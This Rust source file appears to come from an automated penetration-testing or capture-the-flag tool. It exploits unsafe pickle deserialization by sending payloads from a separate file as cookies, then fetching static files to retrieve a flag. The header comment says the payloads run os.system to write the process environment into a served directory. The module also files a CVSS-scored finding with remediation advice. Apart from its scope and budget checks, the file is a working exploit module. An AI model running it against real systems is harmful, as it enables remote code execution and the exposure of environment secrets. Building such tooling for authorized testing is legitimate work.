//! Pickle cookie deserialization.
//!
//! The bookmarks cookie is base64-encoded pickle data. A pickle whose reduce
//! calls `os.system` writes the process environment into the served static
//! directory; the module then fetches that file.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum PickleCookieError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct PickleCookieInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct PickleCookieSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const PICKLES: &str = include_str!("../../../bench/pickle_payloads.txt");

const STATIC_PATHS: &[&str] = &["/static/dh_flag.txt", "/static/dh_env.txt"];

pub async fn run(input: PickleCookieInput) -> Result<PickleCookieSummary, PickleCookieError> {
    let target = Url::parse(&input.target)
        .map_err(|error| PickleCookieError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| PickleCookieError::Setup(error.to_string()))?;
    let mut summary = PickleCookieSummary::default();

    for payload in PICKLES.lines().filter(|line| !line.trim().is_empty()) {
        for name in ["bookmarks", "urls", "data"] {
            for path in ["/list", "/"] {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let cookie = if name == "bookmarks" {
                    format!("bookmarks={payload}; user=deadhand")
                } else {
                    format!("{name}={payload}")
                };
                let _ = client
                    .get(url)
                    .header(reqwest::header::COOKIE, cookie)
                    .send()
                    .await;
                for static_path in STATIC_PATHS {
                    if summary.attempted >= input.max_requests {
                        break;
                    }
                    let Ok(url) = Url::parse(&format!("{origin}{static_path}")) else {
                        continue;
                    };
                    if !scope_ok(&input.scope, &input.budget, &url).await? {
                        continue;
                    }
                    summary.attempted += 1;
                    let Ok(response) = client.get(url.clone()).send().await else {
                        continue;
                    };
                    let text = response.text().await.unwrap_or_default();
                    let Some(flag) = dh_core::flag::find_flag(&text) else {
                        continue;
                    };
                    let finding = create_finding(&input, &url, name, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
        }
    }
    summary
        .notes
        .push("pickle cookie did not expose the flag".to_string());
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, PickleCookieError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &PickleCookieInput,
    url: &Url,
    cookie_name: &str,
    flag: &str,
) -> Result<FindingId, PickleCookieError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| PickleCookieError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("pickle cookie deserialization on {}", url.path()),
        class: VulnClass::Other,
        cwe: Some("CWE-502".to_string()),
        endpoint_id: None,
        param: Some(cookie_name.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A base64 cookie is passed to pickle.loads; a reduce gadget executed a command that exposed the flag."
                .to_string(),
        ),
        remediation: Some(
            "Never unpickle untrusted data; use a signed JSON session store.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "pickle-cookie".to_string(),
        validated_by: Some("pickle-cookie".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "cookie": cookie_name, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("pickle-cookie-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "pickle-cookie"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "pickle-cookie",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
